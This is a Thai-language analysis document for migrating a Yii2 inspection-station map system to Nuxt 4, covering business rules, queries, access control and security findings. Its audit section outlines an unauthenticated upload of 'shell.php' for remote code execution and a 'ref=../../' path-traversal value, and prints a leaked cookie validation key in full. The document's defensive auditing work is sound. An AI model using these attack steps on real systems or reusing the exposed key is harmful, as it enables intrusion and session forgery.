# Phase 0 — Analysis: DLT_INSPECTION_LOCATOR (Yii2 → Nuxt 4)

> เอกสารวิเคราะห์ก่อนเขียนโค้ด ตาม Strangler Fig Approach
> อ้างอิงจากซอร์สโค้ดจริงในสาขา `master` (commit `308fc99`) ณ 16 ส.ค. 2569
> **สถานะ: ยังไม่เริ่ม Phase 1** — ต้องแก้ช่องโหว่ที่ระบุในหัวข้อ 8 และตอบคำถามในหัวข้อ 11 ก่อน

---

## 1. ข้อมูลระบบ (เติมช่องว่างจากโค้ดจริง)

| หัวข้อ | ค่าที่พบในโค้ด | แหล่งอ้างอิง |
|---|---|---|
| ชื่อระบบ (app id) | `DLT_INSPECTION_LOCATOR` | `config/web.php:7` |
| ชื่อที่แสดงผู้ใช้ | ระบบแผนที่สถานตรวจสภาพรถ (ตรอ.) Inspection Locator | `views/inspection/all-map.php:68` |
| Framework | Yii2 basic template `~2.0.14`, PHP `>=5.6`, Bootstrap 4 | `composer.json` |
| Database | **MySQL** — schema `vehicle_inspection_map`, charset `utf8` (ไม่ใช่ utf8mb4) | `config/db.php:5,8` |
| DB2 / TIS-620 | **ไม่มีการต่อ DB2 โดยตรง** — มีเพียงตาราง `tabt_location` ซึ่งเป็นข้อมูล master ที่ import มาจากระบบ legacy (คอลัมน์ UPPERCASE แบบ DB2) | `models/TabtLocation.php` |
| RBAC | ตั้งค่า `yii\rbac\DbManager` + module `mdm/admin` ไว้ **แต่ไม่มี controller ใดเรียกใช้** | `config/web.php:65-73` |
| Authorization ที่ใช้จริง | คอลัมน์ integer `user.role` — `99` = admin, `10` = user | `controllers/SiteController.php:71-77` |
| Authentication | REST API ภายนอกของ DLT (URL เก็บใน `config.code='A002'`), มี kill switch `config.code='A001'` (`Y`/`N`) | `controllers/SiteController.php:144-145` |
| แผนที่ | Google Maps JavaScript API v3.1.18 ผ่าน `2amigos/yii2-google-maps-library` | `config/web.php:21-27` |
| Excel export | **ไม่มี** — ไม่พบ PhpSpreadsheet ใน composer | `composer.json` |
| PDF generate | **ไม่มี** — มีเพียง `yii2assets/yii2-pdfjs` (viewer ฝั่ง client) | `composer.json` |
| Console/Cron | **ไม่มี** — มีเพียง `commands/HelloController.php` ซึ่งเป็น stub ของ Yii | `commands/` |
| ผู้ใช้งาน | 2 กลุ่ม (ดูหัวข้อ 6.1) — ประชาชนดูแผนที่ (ไม่ต้อง login), เจ้าหน้าที่ DLT จัดการข้อมูล (login ผ่าน SSO) | อนุมานจาก routing |

---

## 2. Dependency Graph

```
                        ┌──────────────────────────────────────┐
                        │  web/index.php  →  config/web.php    │
                        │  theme: @app/views → themes/adminlte │
                        └───────────────┬──────────────────────┘
                                        │
        ┌───────────────────────┬───────┴────────┬──────────────────────┐
        │                       │                │                      │
   ┌────▼─────┐          ┌──────▼──────┐   ┌─────▼──────┐        ┌──────▼───────┐
   │ MODULE A │          │  MODULE B   │   │  MODULE C  │        │   MODULE D   │
   │ Auth/Core│          │ Public Map  │   │ Master CRUD│        │  Helpdesk *  │
   └────┬─────┘          └──────┬──────┘   └─────┬──────┘        └──────┬───────┘
        │                       │                │                      │
 SiteController         InspectionController  LocationController   JobController
 UserController         (find/all-map/        TypeCheckController  SystemListController
 UserManagerController   province-map)        OpenTimeController   LineTokenController
 ConfigController                             ManualController     ReportController ✗
        │                       │                │                      │
        │                       │                │                      │
   ┌────▼──────┐         ┌──────▼─────────┐  ┌───▼──────────┐    ┌──────▼──────────┐
   │ User      │         │ VehicleInspec- │  │ InspectionLo-│    │ JobRequest      │
   │ LoginForm │         │ tion           │  │ cation       │    │ SystemList      │
   │ Config    │         │ MapLocation    │  │ TabtLocation │    │ LineToken       │
   │ UserAdmin │         │ SearchLocation │  │ TypeCheck    │    │ Manual, Uploads │
   │ ProfileDlt│         │                │  │ OpenTime     │    │ AdminModel      │
   │ UserDlt   │         │                │  │ Uploads      │    │ OffLocCode      │
   └───────────┘         └────────────────┘  └──────────────┘    └─────────────────┘
        │                       │                    │                    │
        └───────────────────────┴────────┬───────────┴────────────────────┘
                                         │
                              ┌──────────▼──────────┐
                              │ MySQL vehicle_      │
                              │ inspection_map      │
                              └─────────────────────┘

* MODULE D = โค้ดจากระบบ Helpdesk ที่ถูก copy มา — ดูคำถามข้อ 11.1
✗ ReportController = dead code (อ้าง class ที่ไม่มีอยู่จริง) — ดูหัวข้อ 3.5
```

### 2.1 ตารางฐานข้อมูลที่พบ

| ตาราง | Model | ใช้โดย | หมายเหตุ |
|---|---|---|---|
| `vehicle_inspection` | `VehicleInspection` | InspectionController, SiteController | ข้อมูล ตรอ. ชุด "นำเข้า" (มี `PHASE`, `status`) |
| `inspection_location` | `InspectionLocation`, `MapLocation` | LocationController | ข้อมูล ตรอ. ชุด "เจ้าหน้าที่กรอกเอง" — **2 model ชี้ตารางเดียวกัน** |
| `tabt_location` | `TabtLocation` | LocationController | master ตำบล/อำเภอ/จังหวัด (legacy DB2) |
| `type_check` | `TypeCheck` | TypeCheckController, _form | ประเภทรถที่รับตรวจ |
| `open_time` | `OpenTime` | OpenTimeController, _form | วัน-เวลาทำการ |
| `uploads` | `Uploads` | Location/Job | metadata ไฟล์แนบ |
| `config` | `Config` | ConfigController, SiteController | key-value config (**A001, A002 = auth**) |
| `user` | `User` | ทุก module | ผู้ใช้ + SSO cache |
| `auth_item`, `auth_item_child`, `auth_assignment`, `auth_rule` | (mdm/admin) | — | **มีตารางแต่ไม่มีโค้ดเรียกใช้** |
| `job_request`, `system_list`, `line_token`, `manual` | Module D | Helpdesk | ดูข้อ 11.1 |

---

## 3. วิเคราะห์รายไฟล์: หน้าที่ / Business Logic / Query / Auth / JS

### 3.1 `controllers/SiteController.php` (255 บรรทัด) — **ความเสี่ยงสูงสุด**

**หน้าที่:** landing page, login/logout, dashboard admin

**Business rules:**

| # | กฎ | Edge case ที่ต้องรักษาไว้ |
|---|---|---|
| BR-S1 | `actionIndex`: `role==99` → redirect `site/admin`; `role==10` → render `index`; อื่นๆ → redirect `site/login` | ใช้ `@` suppress error — guest (`identity` เป็น `null`) จะตกเข้า else → login. **ต้องได้ผลลัพธ์เดียวกันใน Nuxt middleware** |
| BR-S2 | `actionLogin`: อ่าน `config.A001` — ถ้า `'N'` ใช้ local password hash; ถ้าไม่ใช่ `'N'` (รวมค่า null/ว่าง) ยิง SSO API ที่ `config.A002` | ถ้า `A001` หรือ `A002` ไม่มีแถวใน DB → `->value` บน `null` = fatal error |
| BR-S3 | SSO ตอบ `status==1` → upsert `user` ตาม `data.id` (ไม่ใช่ username ที่กรอก) แล้ว `$model->login()` | `User::find()->where(['username' => $data['id']])` — เทียบ `username` กับ `data.id` แต่ตอนสร้างใหม่ set `username = $model->username` → **ตรรกะไม่สอดคล้อง ดูข้อ 11.2** |
| BR-S4 | ทุกครั้งที่ login สำเร็จ จะ re-hash รหัสผ่านที่ผู้ใช้กรอกลง `password_hash` และเขียน `accessToken` ลง `password_reset_token` | `$user->save()` ไม่เช็ค return — ถ้า validation fail (เช่น `positionDesc` เกิน 120 ตัว) จะเงียบ แล้ว `$model->login()` ล้มเหลวโดยไม่มีข้อความ |
| BR-S5 | `status` ถูก set เป็น `10` เสมอตอน login | ผู้ใช้ที่ถูก disable (`status=0`) จะถูก **re-enable อัตโนมัติ** ถ้ายัง login SSO ผ่าน |
| BR-S6 | `actionAdmin`: นับจำนวน ตรอ. แยกตาม `type_check` | ถ้าตารางว่าง `$rawData[0]` ไม่มี → `$cols` undefined → `sort => FALSE` |

**Query (ActiveRecord → SQL เทียบเท่า):**
```sql
-- actionAdmin (raw SQL อยู่แล้ว, ไม่มี parameter)
SELECT COUNT(vehicle_inspection.type_check) AS cunt, vehicle_inspection.type_check
FROM vehicle_inspection GROUP BY vehicle_inspection.type_check;

-- Config::findOne(['code' => 'A002'])
SELECT * FROM config WHERE code = ? LIMIT 1;

-- User::find()->where(['username' => $data['id']])->one()
SELECT * FROM user WHERE username = ? LIMIT 1;

-- User::findByUsername() (ใช้ใน LoginForm)
SELECT * FROM user WHERE username = ? AND status = 10 LIMIT 1;

-- User::findIdentity()
SELECT * FROM user WHERE id = ? AND status = 10 LIMIT 1;
```

**Auth:** `AccessControl` มี `'only' => ['logout']` → **คุ้มครองเฉพาะ `logout`** เท่านั้น (rule ที่ระบุ `index`,`admin` ไม่มีผล เพราะ `only` กรองไปแล้ว)
**JS/AJAX:** ไม่มี

---

### 3.2 `controllers/InspectionController.php` (296 บรรทัด) — Public Map + CRUD

**หน้าที่:** แสดงแผนที่สาธารณะ + CRUD `vehicle_inspection` แบบ AJAX modal (hoaaah/yii2-ajaxcrud-bs4)

**Business rules:**

| # | กฎ | Edge case |
|---|---|---|
| BR-I1 | `actionAllMap`: ดึง ตรอ. **ทั้งหมด** ไม่มี filter, render marker ทุกจุด | ถ้าข้อมูลหลักพัน marker → หน้าเว็บค้าง; แถวที่ `lat`/`lng` เป็น `NULL` จะสร้าง marker ที่ `(0,0)` กลางมหาสมุทร |
| BR-I2 | `actionProvinceMap`: filter `PHASE = 3` | คอลัมน์ `PHASE` **ไม่ได้ประกาศใน `rules()`** และ view `province-map.php` **ไม่มีอยู่จริง** → 500 |
| BR-I3 | `actionFind`: `new InspectionLocationSearch()` แต่ **ไม่ได้ `use app\models\InspectionLocationSearch`** | → Fatal error "Class not found". **ปัจจุบันหน้านี้พังอยู่** |
| BR-I4 | ศูนย์กลางแผนที่ hardcode `14.1868722, 100.8088285` zoom 10 | จุดนี้อยู่ จ.ปทุมธานี — ไม่ได้ center ตามตำแหน่งผู้ใช้ |
| BR-I5 | `actionBulkdelete`: `explode(',', post('pks'))` แล้ววนลบ | ไม่มี transaction — ลบครึ่งทางแล้ว error = ข้อมูลค้าง |

**Query:**
```sql
SELECT * FROM vehicle_inspection;                    -- actionAllMap
SELECT * FROM vehicle_inspection WHERE PHASE = 3;    -- actionProvinceMap
SELECT * FROM vehicle_inspection WHERE id = ?;       -- findModel
-- VehicleInspectionSearch::search() → andFilterWhere(['like', <col>, <val>]) ทุกคอลัมน์:
SELECT * FROM vehicle_inspection
WHERE (id = ?) AND (lat = ?) AND (lng = ?)
  AND (lic_no LIKE ?) AND (exp_date LIKE ?) AND (exp_year LIKE ?) AND (exp_re LIKE ?)
  AND (name LIKE ?) AND (addr LIKE ?) AND (tambon LIKE ?) AND (amphur LIKE ?)
  AND (province LIKE ?) AND (province_ab LIKE ?) AND (tel LIKE ?)
  AND (type_check LIKE ?) AND (permit_name LIKE ?);
-- หมายเหตุ: andFilterWhere ตัดเงื่อนไขที่ค่าว่างออกอัตโนมัติ
```

**Auth:** `VerbFilter` เท่านั้น (บังคับ POST สำหรับ delete/bulkdelete) — **ไม่มี AccessControl เลย**
**JS/AJAX:** `renderAjax` คืน JSON `{title, content, footer}` ให้ modal, `forceReload: '#crud-datatable-pjax'`, Google Maps widget

---

### 3.3 `controllers/LocationController.php` (322 บรรทัด) — Master CRUD + File Upload

**Business rules:**

| # | กฎ | Edge case |
|---|---|---|
| BR-L1 | `actionCreate` ถูก comment ทิ้งทั้งหมด เหลือ `return $this->render('line')` | view `line.php` **ไม่มีอยู่** → หน้าสร้างข้อมูลใหม่พังอยู่ |
| BR-L2 | `actionUpdate` ใช้ layout `page`, โหลด dropdown ตำบล + preview รูป ก่อน validate | — |
| BR-L3 | `actionDelete` ลบ directory `web/photo/<ref>` → ลบแถว `uploads` → ลบ record | ไม่มี transaction; ถ้า `ref` ว่าง จะลบ `web/photo/` ทั้งโฟลเดอร์ |
| BR-L4 | `actionSearch(q)`: ค้นตำบล/อำเภอ/จังหวัด จาก `LOC_FULL_DESC` limit 20, ต้องพิมพ์ ≥ 4 ตัวอักษร (`minimumInputLength` ฝั่ง client) | ถ้า `q` เป็น `null` จะ **ไม่ return อะไรเลย** (implicit `null`) → Select2 error |
| BR-L5 | Upload: สร้างโฟลเดอร์ `web/photo/<ref>` + `/thumbnail` perm `0777`, ตั้งชื่อไฟล์ `md5(baseName + time())`, ย่อรูปกว้าง 250px | `isImage()` เรียก `getimagesize()` ผ่าน **URL** ไม่ใช่ path → ต้องเปิด `allow_url_fopen` และช้ามาก |
| BR-L6 | `ref` สร้างจาก `substr(generateRandomString(), 5)` | `substr($s, 5)` = ตัด 5 ตัวแรกทิ้ง (ไม่ใช่เอา 5 ตัวแรก) — ได้ string ยาว ~27 ตัว |

**Query:**
```sql
SELECT * FROM inspection_location WHERE id = ?;                 -- findModel
SELECT * FROM tabt_location WHERE LOC_CODE = ?;                 -- getCheckLocCode
SELECT LOC_CODE, LOC_FULL_DESC FROM tabt_location
  WHERE LOC_FULL_DESC LIKE ? LIMIT 20;                          -- actionSearch
SELECT * FROM uploads WHERE ref = ?;                            -- getInitialPreview
SELECT * FROM uploads WHERE upload_id = ?;                      -- actionDeletefileAjax
DELETE FROM uploads WHERE ref = ?;                              -- actionDelete
-- relations
SELECT * FROM tabt_location WHERE LOC_CODE = ? LIMIT 1;         -- getLocDesc
SELECT * FROM type_check   WHERE code = ? LIMIT 1;              -- getTypeCheck
SELECT * FROM open_time    WHERE code = ? LIMIT 1;              -- getOpenTime
```

**Auth:** `VerbFilter` เท่านั้น — **ไม่มี AccessControl**
**JS/AJAX:** Select2 remote (`/location/search`), bootstrap-fileinput (`/location/upload-ajax`, `/location/deletefile-ajax`), `pigolab/locationpicker` CoordinatesPicker ผูก lat/lng/google_place ผ่าน jQuery selector, `data-confirm` ของ Yii

---

### 3.4 `controllers/Apiv6Controller.php` (54 บรรทัด) — Proxy ไป API กลาง

**Business rules:**

| # | กฎ | Edge case |
|---|---|---|
| BR-A1 | สร้าง key รายวัน: `'In$' . Y . d . 'Pt' . (((d*3)+(m*5))*2) . 'i0n'` timezone `Asia/Bangkok` | เปลี่ยนทุกเที่ยงคืน — request ที่คร่อมเที่ยงคืนจะ fail |
| BR-A2 | POST `{key, datalink}` ไป `https://api.dlt.go.th/inspection/details.php` พร้อม `Referer: https://v6inspection.dlt.go.th` | **ปิด TLS verification ทั้ง peer และ host** |
| BR-A3 | คืน `$data_arr['datas'] ?: ['error' => ...]` | `?:` จับทั้ง `null`, `''`, `0`, `[]` → array ว่างกลายเป็น error |

**Auth:** **ไม่มีเลย** — endpoint เปิดสาธารณะ

---

### 3.5 Module D (Helpdesk) — `JobController`, `ReportController`, `SystemList`, `LineToken`, `Manual`

โค้ดชุดนี้เป็นระบบ **แจ้งปัญหา/Helpdesk** ที่ถูกคัดลอกมาจากโปรเจกต์อื่น ไม่เกี่ยวกับ "แผนที่ ตรอ." โดยตรง

- `JobController` — CRUD คำร้องแจ้งปัญหา + แจ้งเตือน **LINE Notify** (`https://notify-api.line.me` — **บริการนี้ปิดตัวไปแล้วตั้งแต่ 31 มี.ค. 2568**) + upload ไฟล์ (โค้ดซ้ำกับ `LocationController` 100%)
- `ReportController` — **dead code**: อ้าง `app\models\Booking`, `BookingSearch`, `PblPerson`, `Entryform`, `ActiveDataProvider` ที่ไม่มี `use` และไม่มีไฟล์ → fatal error ทุก action
- `JobController` — `use app\models\Room;` เป็น class ที่ไม่มีอยู่ (unused import จึงยังไม่ fatal)

**สรุป:** ต้องตัดสินใจก่อนว่าจะย้ายหรือทิ้ง (คำถามข้อ 11.1)

---

## 4. โค้ดซ้ำซ้อนที่ต้องรวมเป็น service/composable กลาง

| # | โค้ดที่ซ้ำ | ไฟล์ต้นทาง | ปลายทางใน Nuxt 4 |
|---|---|---|---|
| DUP-1 | ระบบ upload/thumbnail/delete ทั้งชุด (`Uploads()`, `CreateDir()`, `removeUploadDir()`, `getInitialPreview()`, `getTemplatePreview()`, `createThumbnail()`, `isImage()`, `actionDeletefileAjax()`) — **เหมือนกันบรรทัดต่อบรรทัด** ต่างแค่ชื่อ model | `LocationController.php:195-321`, `JobController.php:279-403` | `server/services/upload.service.ts` + `app/components/FileUploader.vue` |
| DUP-2 | AJAX-CRUD boilerplate (`isAjax` → JSON `{title, content, footer}`) 4 action ต่อ controller | `InspectionController`, `UserController` และ CRUD ที่ generate จาก gii ทั้งหมด | `<DataTable>` + `<CrudModal>` component + `useCrud()` composable |
| DUP-3 | `*Search::search()` — pattern `andFilterWhere(['like', ...])` เหมือนกัน 12 ไฟล์ | `models/*Search.php` | `server/utils/query-builder.ts` (whitelist column + parameterized) |
| DUP-4 | Google Maps marker + InfoWindow HTML | `views/inspection/all-map.php`, `views/inspection/find.php`, `views/location/view.php` | `app/components/InspectionMap.vue` |
| DUP-5 | `InspectionLocation` กับ `MapLocation` = ตารางเดียวกัน คนละ `rules()` | `models/InspectionLocation.php`, `models/MapLocation.php` | รวมเป็น schema เดียว + scenario (คำถามข้อ 11.3) |
| DUP-6 | Redirect ตาม role (`role==99`) กระจายใน controller | `SiteController:71-77,97-105`, `JobController:52,68` | `app/middleware/role.ts` + `server/utils/auth.ts` |

---

## 5. RBAC Matrix (สภาพจริงที่ตรวจพบ)

**ไม่สามารถดึงจาก `auth_item` / `auth_item_child` / `auth_assignment` ได้** เพราะไม่มีโค้ดใดในระบบเรียกใช้ RBAC เลย — ตั้งค่า `DbManager` ไว้แต่ไม่มี `'roles' => ['<permission>']` หรือ `Yii::$app->user->can()` ปรากฏใน `controllers/` แม้แต่ที่เดียว

Authorization ที่ **ทำงานจริง** คือคอลัมน์ `user.role` (integer) เท่านั้น:

| Route | Guest | role = 10 (user) | role = 99 (admin) | บังคับใช้ที่ไหน |
|---|---|---|---|---|
| `site/index` | → login | render `index` | → `site/admin` | if/else ใน action |
| `site/admin` | → login | render `index` | render `index-admin` | if/else ใน action |
| `site/login` | ✅ | ✅ | ✅ | — |
| `site/logout` | ❌ 403 | ✅ | ✅ | `AccessControl` (ที่เดียวในระบบ) |
| `inspection/*` (index, find, all-map, view, **create, update, delete, bulkdelete**) | ✅ **เข้าได้หมด** | ✅ | ✅ | **ไม่มี** |
| `location/*` (index, view, update, delete, **upload-ajax, deletefile-ajax**) | ✅ **เข้าได้หมด** | ✅ | ✅ | **ไม่มี** |
| `user/*`, `user-manager/*` (สร้าง/ลบผู้ใช้) | ✅ **เข้าได้หมด** | ✅ | ✅ | **ไม่มี** |
| `config/*` (แก้ URL auth API) | ✅ **เข้าได้หมด** | ✅ | ✅ | **ไม่มี** |
| `type-check/*`, `open-time/*`, `system-list/*`, `line-token/*`, `manual/*` | ✅ **เข้าได้หมด** | ✅ | ✅ | **ไม่มี** |
| `job/index` | 💥 fatal (`identity->role` บน null) | เห็นเฉพาะของตนเอง (`question_by = username`) | → `index-admin` | if/else ใน action |
| `job/index-admin` | 💥 fatal | → `index` | เห็นทั้งหมด | if/else ใน action |
| `apiv6/data-link` | ✅ **เข้าได้** | ✅ | ✅ | **ไม่มี** |

➡️ **Matrix เป้าหมายสำหรับ Nuxt 4 ต้องออกแบบใหม่ทั้งหมด** ไม่ใช่แปลงของเดิม — ดูหัวข้อ 8.1 และคำถามข้อ 11.4

---

## 6. Compatibility Checklist — คำตอบจากการวิเคราะห์

| ข้อ | สถานะ | รายละเอียด |
|---|---|---|
| Session/Auth bridge | ⚠️ ต้องออกแบบ | Yii2 ใช้ identity cookie ชื่อ `DLT_INSPECTION_LOCATOR` + `enableAutoLogin` 30 วัน. แผน: Yii2 `api/` module ออก JWT (RS256) → Nuxt เก็บใน httpOnly cookie. ผู้ใช้ที่ค้าง session เดิมจะต้อง login ใหม่ 1 ครั้ง (ยอมรับได้ ถ้า deploy นอกเวลาราชการ) |
| RBAC | 🔴 ต้องสร้างใหม่ | ไม่มี permission matrix ให้ map — ดูหัวข้อ 5 |
| CSRF | ⚠️ | Yii2 เปิด CSRF อัตโนมัติผ่าน `ActiveForm` แต่ `apiv6`, `upload-ajax`, `deletefile-ajax` เป็น endpoint ที่ `echo json` ตรงๆ. Nitro: ใช้ `nuxt-csurf` หรือ double-submit cookie + `SameSite=Lax` |
| File upload | 🔴 ต้องย้าย + แก้ | ปัจจุบันเก็บใน `web/photo/<ref>/` (อยู่ใน document root, perm 0777, ไม่จำกัดชนิด/ขนาด). ต้องย้ายออกนอก public → `storage/photo/` + serve ผ่าน `server/api/files/[...path].get.ts` ที่เช็คสิทธิ์. โฟลเดอร์เดิมต้อง migrate พร้อม mapping ตาราง `uploads` |
| Excel export | ✅ N/A | ไม่มีในระบบเดิม — ถ้าต้องการเพิ่มค่อยใช้ `exceljs` |
| PDF | ✅ N/A | ไม่มี server-side PDF generation |
| Thai encoding | ⚠️ | MySQL charset `utf8` (3-byte) **ไม่ใช่ `utf8mb4`** → emoji และอักขระบางตัวเสียหาย. `tabt_location` เป็นข้อมูล legacy จาก DB2 ที่ import แล้ว — ต้อง verify ก-ฮ + สระ + วรรณยุกต์ ตอน dump. **แนะนำ migrate เป็น `utf8mb4_unicode_ci` ก่อนย้าย** |
| วันที่ พ.ศ./ค.ศ. | ⚠️ | เก็บเป็น ค.ศ. ในฐานข้อมูล. `MyDate::getDateThaifull()` แปลงเป็น พ.ศ. (+543) ตอนแสดงผล. `MyDate::getShort()` มี **bug**: `case 'ก.ค.'` ซ้ำ 2 ครั้ง (บรรทัด 28 คืน `'01'` และบรรทัด 34 คืน `'07'`) → ก.ค. ถูกแปลงเป็นเดือน **มกราคม**. `getShort()` ยังคืนค่าที่มีช่องว่างต่อท้าย (`'02 '`). `getMonth()` ประกาศเป็น non-static แต่ไม่มีใครเรียก. `MyDate` ยังใช้ `ereg_replace()` ที่ **ถูกถอดออกตั้งแต่ PHP 7** → fatal ทันทีที่เรียก `getShort()` |
| DB connection | ✅ | MySQL — Nitro ใช้ `mysql2` connection pool. ไม่ต้องใช้ `ibm_db` |
| Cron/Console | ✅ N/A | ไม่มี console command ที่ใช้งานจริง |

---

## 7. JavaScript / AJAX / jQuery ที่ฝังใน View (ต้องเขียนใหม่เป็น Vue)

| ที่มา | เทคโนโลยีเดิม | ปลายทาง Nuxt 4 |
|---|---|---|
| `views/location/_form.php:24-41` | Select2 remote AJAX → `/location/search` | `<LocationAutocomplete>` + `$fetch('/api/locations/search')` |
| `views/location/_form.php:78-114` | `pigolab/locationpicker` — jQuery selector ผูก input lat/lng/place | `<MapPicker>` (`v-model:lat`, `v-model:lng`) |
| `views/location/_form.php:124-140` | bootstrap-fileinput → `/location/upload-ajax` | `<FileUploader>` + `useUpload()` |
| `views/inspection/*.php` | `dosamigos\google\maps` render JS ฝั่ง server | `<InspectionMap>` — โหลด Google Maps JS ฝั่ง client, marker data มาจาก API |
| `InspectionController`, `UserController` | `renderAjax` + Pjax `#crud-datatable-pjax` | `<DataTable>` + `<CrudModal>` (state ผ่าน Pinia) |
| `JobController` | `\dominus77\sweetalert2\Alert` flash | Pinia store + `<Toast>` |
| ทั้งระบบ | jQuery 3, Bootstrap 4, AdminLTE 3, kartik widgets ~20 ตัว | Tailwind CSS + Vue 3 component ล้วน |

---

## 8. 🚨 ช่องโหว่ความปลอดภัยที่พบ (หยุดรายงานตามกฎข้อ 2)

> **ต้องแก้ในระบบ Yii2 ปัจจุบันทันที ไม่ต้องรอ migration** — ช่องโหว่ SEC-1 ถึง SEC-4 เปิดให้ผู้ไม่ประสงค์ดีเข้าควบคุมระบบได้จากอินเทอร์เน็ตโดยไม่ต้อง login

### SEC-1 🔴 CRITICAL — ไม่มี Authentication/Authorization บน CRUD controller ทุกตัว

**ไฟล์:** `controllers/{Location,Inspection,User,UserManager,Config,TypeCheck,OpenTime,SystemList,LineToken,Manual}Controller.php` — มีเพียง `VerbFilter` ไม่มี `AccessControl`

**ผลกระทบ:** ผู้ใช้ที่ไม่ได้ login สามารถ:
- `POST /user/create` → **สร้างบัญชีผู้ใช้ใหม่** / `POST /user/bulkdelete` → ลบผู้ใช้ทั้งหมด
- `POST /config/update?id=<A002>` → **เปลี่ยน URL ของ auth API ไปยังเซิร์ฟเวอร์ของผู้โจมตี** → ยึดระบบ login ทั้งหมด
- `POST /config/update?id=<A001>` → ตั้ง `A001='N'` → ปิด SSO
- `POST /inspection/bulkdelete` → ลบข้อมูล ตรอ. ทั้งประเทศ

**แนวทางแก้ (Yii2 — ทำทันที):**
```php
// controllers/BaseAuthController.php — ให้ทุก CRUD controller extends ตัวนี้
<?php
namespace app\controllers;

use yii\web\Controller;
use yii\filters\AccessControl;

abstract class BaseAuthController extends Controller
{
    /** role ขั้นต่ำที่เข้าถึง controller นี้ได้ (override ใน subclass) */
    protected const MIN_ROLE = 10;

    public function behaviors()
    {
        return array_merge(parent::behaviors(), [
            'access' => [
                'class' => AccessControl::class,
                'rules' => [
                    [
                        'allow' => true,
                        'roles' => ['@'],
                        'matchCallback' => function () {
                            $identity = \Yii::$app->user->identity;
                            return $identity !== null
                                && (int) $identity->role >= static::MIN_ROLE;
                        },
                    ],
                ],
            ],
        ]);
    }
}
```
```php
// controllers/ConfigController.php  (และ User/UserManager/SystemList/LineToken เช่นกัน)
class ConfigController extends BaseAuthController
{
    protected const MIN_ROLE = 99;   // admin เท่านั้น
    // ...behaviors() เดิมให้ merge verbs เข้ากับ parent::behaviors()
}
```
```php
// controllers/InspectionController.php — public เฉพาะ action อ่านแผนที่
class InspectionController extends BaseAuthController
{
    public function behaviors()
    {
        $behaviors = parent::behaviors();
        // เปิดสาธารณะเฉพาะ 3 action นี้
        $behaviors['access']['except'] = ['find', 'all-map', 'province-map'];
        return $behaviors;
    }
}
```

**ปลายทาง Nuxt 4:** `server/utils/auth.ts` → `requireRole(event, 99)` เรียกใน **ทุก** `server/api/**` ที่แก้ไขข้อมูล (ห้ามพึ่ง `app/middleware/` ฝั่ง client อย่างเดียว)

---

### SEC-2 🔴 CRITICAL — Unauthenticated Arbitrary File Upload → Remote Code Execution

**ไฟล์:** `controllers/LocationController.php:195-259` (`actionUploadAjax`, `actionUploadimg`, `Uploads()`), เหมือนกันที่ `controllers/JobController.php:279-343`

**สาเหตุ 3 ชั้นซ้อนกัน:**
1. ไม่มี auth — ใครก็เรียก `POST /location/upload-ajax` ได้
2. **ไม่ validate นามสกุล/MIME/ขนาด** — `$file->extension` ถูกใช้ต่อท้ายชื่อไฟล์ตรงๆ (`accept="image/*"` ใน `_form.php:126` เป็น client-side เท่านั้น bypass ได้)
3. บันทึกลง `web/photo/` ซึ่งอยู่ **ใน document root** และ `createDirectory(..., 0777)`

**ผลกระทบ:** `POST /location/upload-ajax` พร้อม `upload_ajax[]=shell.php` และ `ref=x` → ไฟล์ไปอยู่ที่ `web/photo/x/<md5>.php` → เรียก `https://<host>/photo/x/<md5>.php` → **รันโค้ด PHP บนเซิร์ฟเวอร์**

**ช่องโหว่ซ้อน — Path Traversal:** `$ref = Yii::$app->request->post('ref')` ถูกนำไปต่อ path โดยตรง (`LocationController.php:222`) → ส่ง `ref=../../` เขียนไฟล์ออกนอก `web/photo/` ได้

**แนวทางแก้ (Yii2 — ทำทันที):**
```php
private const ALLOWED_EXT  = ['jpg', 'jpeg', 'png', 'gif', 'webp'];
private const ALLOWED_MIME = ['image/jpeg', 'image/png', 'image/gif', 'image/webp'];
private const MAX_BYTES    = 5 * 1024 * 1024;   // 5 MB

/** ref ต้องเป็น [A-Za-z0-9_-] เท่านั้น กัน path traversal */
private function sanitizeRef(?string $ref): string
{
    if ($ref === null || !preg_match('/^[A-Za-z0-9_-]{8,64}$/', $ref)) {
        throw new \yii\web\BadRequestHttpException('invalid ref');
    }
    return $ref;
}

private function validateUpload(\yii\web\UploadedFile $file): void
{
    $ext = strtolower($file->extension);
    if (!in_array($ext, self::ALLOWED_EXT, true)) {
        throw new \yii\web\BadRequestHttpException('ชนิดไฟล์ไม่ได้รับอนุญาต');
    }
    if ($file->size > self::MAX_BYTES) {
        throw new \yii\web\BadRequestHttpException('ไฟล์ใหญ่เกิน 5 MB');
    }
    // ตรวจ MIME จากเนื้อไฟล์จริง ไม่เชื่อ header ของ client
    $mime = (new \finfo(FILEINFO_MIME_TYPE))->file($file->tempName);
    if (!in_array($mime, self::ALLOWED_MIME, true)) {
        throw new \yii\web\BadRequestHttpException('เนื้อหาไฟล์ไม่ใช่รูปภาพ');
    }
    // ยืนยันว่าเป็นภาพจริงด้วย getimagesize บน path ในเครื่อง (ไม่ใช่ URL)
    if (@getimagesize($file->tempName) === false) {
        throw new \yii\web\BadRequestHttpException('ไฟล์ภาพเสียหาย');
    }
}

// ตั้งชื่อไฟล์จากนามสกุลที่ผ่าน whitelist แล้วเท่านั้น
$realFileName = bin2hex(random_bytes(16)) . '.' . $ext;
```
**และปิดการรัน PHP ในโฟลเดอร์อัปโหลด** — สร้าง `web/photo/.htaccess`:
```apache
php_flag engine off
RemoveHandler .php .phtml .php3 .php4 .php5 .php7 .phar
RemoveType .php .phtml .php3 .php4 .php5 .php7 .phar
<FilesMatch "\.(?i:php|phtml|phar|ph[0-9]|cgi|pl|py|sh|htaccess)$">
    Require all denied
</FilesMatch>
```
> ถ้าใช้ Nginx: `location ^~ /photo/ { location ~ \.php$ { return 403; } }`

**ปลายทาง Nuxt 4:** เก็บไฟล์นอก public (`storage/photo/`) + serve ผ่าน `server/api/files/[id].get.ts` ที่เช็คสิทธิ์ + validate MIME ด้วย magic bytes + ตั้งชื่อไฟล์เองทั้งหมด

---

### SEC-3 🔴 CRITICAL — Credentials และ API Key ถูก commit ลง Git

| ความลับ | ไฟล์ | ค่าที่รั่ว |
|---|---|---|
| MySQL root password | `config/db.php:6-7` | `root` / รหัสผ่านเขียนตรงในไฟล์ |
| `cookieValidationKey` | `config/web.php:17` | `wdsd7HzCMY9jDjSKdWCuFEVkP_fFdHhTsdfdseDLT_INSPECTION_LOCATOR` |
| Google Maps API key | `config/web.php:23`, `views/location/_form.php:79` | `AIzaSy…` (ตัดทอน — ต้องหมุนคีย์ใหม่) |

